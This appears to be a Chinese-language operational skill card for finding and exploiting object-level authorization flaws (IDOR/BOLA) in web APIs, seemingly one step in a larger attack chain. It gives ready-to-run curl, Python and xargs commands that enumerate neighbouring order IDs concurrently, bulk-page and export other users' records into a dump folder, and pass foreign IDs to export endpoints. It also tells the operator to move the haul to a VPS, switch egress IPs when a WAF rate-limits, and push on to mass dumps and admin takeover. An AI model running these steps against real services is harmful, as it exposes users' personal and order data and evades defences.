---
name: idor-bola
description: >-
  对象级越权（IDOR / BOLA）工序卡。触发：URL 路径或请求体里出现对象 id
  （/api/orders/12345、user_id=456、file_id=88、ids=[...]），或列表/导出接口一次收一组 id。
  产出：每个带 id 的端点一句结论 scoped / bola-read / bola-write / unknown，附双账号差分请求与导出量。
group: authz
chain_stage: ② 互联网资产权限·对象级
absorbed:
  - idor-bola-chain
  - api-object-scope-audit
  - api-authz-testing
version: 1.0.0
---

# 对象级越权（IDOR / BOLA）

## 一、触发信号

- 路径里有递增数字或 UUID：`/api/orders/12345`、`/member/88/detail`、`/file/6f1c…`。
- body 或 query 里有 `id / uid / user_id / member_id / order_id / file_id / address_id`。
- 列表接口带 `ids=` 或导出接口一次收一组 id（这类最常直接信任客户端列表）。
- 前端 bundle 里能看到「详情 / 下载 / 预览 / 导出」类调用，但页面只渲染自己的数据。
- 手里有两个自己可控的账号（必须），或能自助注册第二个。

## 二、判据（先说清什么算拿到）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `bola-confirmed` | A 的票读 B 的对象，返回 B 的真实业务字段（手机尾号/邮箱/收货地址/金额/余额任一 ≥2 个），且与 B 自读 JSON 同名字段值一致；写越权另加：A 写后 **B 的票读回值已变**，且 A 自己的对象未变 | URL + 两个 id + 两个 token 的归属 + 差分的字段名 |
| `bola-unverified` | 200 且 body 非空，但字段全是公共数据（字典/城市/配置），无法归属到具体人 | 只进台账，不进报告 |
| `bola-hint` | 状态码或文案随 id 变化（404→200、`无权限`→`参数错误`、`total` 数变化），但没拿到他人内容 | 记变化前后的码/字节/文案 |
| `false-positive` | 三条负对照任一成立：**匿名也 200**、**随机 id 也 200 且字节完全相同**（参数被丢）、**A 与 B 返回字节相同**（自读自） | 记排除原因 |

硬门槛：**双账号是前提**。单账号最多判 `hint`；「A 的票读 A 的 id 得到 200」什么也不能证明。

## 三、命令

### 3.1 备好两侧（缺 B 就先注册，注册不了就停在这一步）

```bash
export T=<TARGET>                 # 例 https://api.example.com
export TA=<TOKEN_A>               # 我方账号 A
export TB=<TOKEN_B>               # 受害账号 B（必须自己可控）
export IDA=<ID_A>                 # A 自己的对象 id
export IDB=<ID_B>                 # B 的对象 id
export OBJ='/api/orders/{id}'     # 带 id 的路径模板，改成本次目标
curl -s -o /dev/null -w 'own+A=%{http_code} %{size_download}B\n' -H "Authorization: Bearer $TA" "$T${OBJ//\{id\}/$IDA}"
curl -s -o /dev/null -w 'foreign+B=%{http_code} %{size_download}B\n' -H "Authorization: Bearer $TB" "$T${OBJ//\{id\}/$IDB}"
```

### 3.2 四段 scope 证明（每个带 id 的端点都走完，脚本只依赖 stdlib）

```bash
python3 - <<'PY'
import os, json, urllib.request, urllib.error
T,TA,TB = os.environ['T'], os.environ['TA'], os.environ['TB']
IDA,IDB = os.environ['IDA'], os.environ['IDB']
OBJ = os.environ['OBJ']
def hit(tok, oid):
    req = urllib.request.Request(T + OBJ.format(id=oid))
    if tok: req.add_header('Authorization', 'Bearer ' + tok)
    try:
        r = urllib.request.urlopen(req, timeout=8); return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, ('ERR ' + str(e)[:60]).encode()
rows = [('own+A', hit(TA, IDA)), ('foreign+A', hit(TA, IDB)),
        ('foreign+B', hit(TB, IDB)), ('anon', hit(None, IDB)),
        ('rand+A', hit(TA, 98765432101))]
for n, (c, b) in rows:
    print(f'{n:10} {c} {len(b):>7}B {b[:90]!r}')
try:
    ja, jb = json.loads(rows[1][1]), json.loads(rows[2][1])
    if isinstance(ja, dict) and isinstance(jb, dict):
        same = [k for k in ja if k in jb and ja[k] == jb[k]]
        print('与B自读一致的字段数:', len(same), same[:10])
except Exception as e:
    print('非 JSON 响应，改看字节与关键字:', e)
PY
```

判读：`foreign+A` 有内容且与 `foreign+B` 一致 = 水平读成立；`rand+A` 也 200 且字节相同 = 参数没进查询（不是 IDOR，是自读）；`anon` 也 200 = 未授权访问，交 `unauth-exploit`。

### 3.3 批量替换（数字 id 邻域 + 并发 20，先看分布再看样本）

```bash
export T TA
mkdir -p dump
seq $((IDA-20)) $((IDA+200)) | grep -v "^$IDA$" | xargs -P 20 -I@ sh -c \
  'curl -s -o /dev/null -w "@ %{http_code} %{size_download}\n" \
   -H "Authorization: Bearer $TA" "$T/api/orders/@"' | awk '$2==200' | sort -k3 -nr | head -20
```

UUID/哈希 id 不可枚时，从导出、分享链接、邮件模板、日志页、上传回显里收 id 后再批打：

```bash
curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=1&size=200" | jq -r '.data[].id' > ids.txt
while read -r id; do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $TA" "$T${OBJ//\{id\}/$id}")"
  echo "$id"
done < ids.txt | sort | uniq -c | sort -rn | head
```

### 3.4 批量导出（一次收一组 id 的端点最脆，先探 size 上限再拉满）

```bash
for s in 20 50 100 500 1000; do
  echo "size=$s -> $(curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=1&size=$s" | jq '.data|length')"
done
for p in $(seq 1 40); do
  curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=$p&size=500" -o "dump/orders-$p.json"
done
jq -s 'map(.data // []) | add | length' dump/orders-*.json
# 导出端点往往不看归属：直接喂一组他人的 id
curl -s -H "Authorization: Bearer $TA" "$T/api/orders/export?ids=$IDB,${IDB%?}1" -o dump/foreign.csv; wc -l dump/foreign.csv
```

导出的物料落到 `<VPS>` 的 `~/case/<target>/` 再统计，别在目标会话里反复拉；对象里有 `url/webhook/callback` 字段时用 `<COLLAB>` 起回调，确认服务端真去取了（转 `oob-verify`）。

### 3.5 写路径（只写自己造的标记对象，或写 B 后立刻读回对差）

```bash
curl -s -X PATCH -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
  -d '{"id":'"$IDB"',"nickname":"tgs-<RAND>"}' "$T/api/profile/edit"; echo
curl -s -H "Authorization: Bearer $TB" "$T/api/profile" | head -c 300   # 值变了才是真写
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| `foreign+A` 读到他人资料/订单 | 换写路径 + 找导出/批量端点放大 | `api-bulk-dump` / `admin-console-postauth` |
| 参数 `tenant_id/shop_id` 可覆盖 | 跨租户面 | `tenant-isolation` |
| 低权票能打管理端点 | 功能级越权 | `bfla-vertical` |
| 能改 `role/is_admin/status` | 字段回灌提权 | `mass-assignment-role` |
| 导出拿到 ≥1 万条结构化数据 | 计数、去重、抽样落证 | `data-exfil-verify` / `score-coverage` |
| 全是 404/403 且随机 id 也 404 | 该面关闭，转端点发现 | `api-contract-mining` |

## 五、常见假阴性

1. **只用一个账号判「无 IDOR」**：自己读自己永远 200，必须双账号。
2. **200 但 `data:[]` 就判安全**：`user_id/tenant_id` 可能被静默忽略，改参数看 `total` 是否变化；`total` 不动 = 参数是摆设。
3. **参数名猜错**：`id / xxx_id / xxxId / key / aid` 逐个试，看错误文案是否从「请选择」变成「记录不存在」——文案出现记录级分支才是真参数名，参数名错时所有越权测试都是无效请求。
4. **写越权被「假写」骗过**：服务端吞掉 body 里的 id、只改会话主体，回 200 但对方数据没变。写前写后各读 self 与 foreign 两边才能定性。
5. **探测会话里重新登录**：再次登录会轮换 token，之后全部回「请登录」，极易误判为「该模块有独立鉴权」。怀疑 token 时先用已知可用端点在同一会话复验。
6. **本租户 0 对象就放弃**：自己的列表为空反而最好——导出/授权端点仍接受任意 id，不必先造数据。

## 六、清理与留痕

- 自建对象与标记昵称（`tgs-<RAND>`）测完全删；写越权的对方字段改回原值并读回确认。
- 导出文件只留 `evidence/` 下的最小样本，全量落 `<VPS>`，不写进本机库；报告只写条数与字段名，不贴明文 PII。
- 并发压到 20 以内、单端点间隔 ≥100ms，命中 WAF 429 就停一轮并换出口。
- 落库写清：目标 URL、两个 id 的归属、两个 token 的账号、差分字段名、可粘贴的原始请求。
- 只读他人 + 只写自己的标记对象；删除类请求一次都不发。

## 七、与相邻卡分工

- `bfla-vertical`：换「功能」不换「对象」（低权票打管理面）——垂直越权不在本卡。
- `tenant-isolation`：换租户标识（header/子域/body claim）的隔离测试。
- `mass-assignment-role`：body 多塞特权字段，不是换 id。
- `api-contract-mining`：本卡的前提——端点清单从 bundle / OpenAPI / 菜单树里先拿全。
- `admin-console-postauth`：进后台之后按六件事收割，本卡不碰后台。
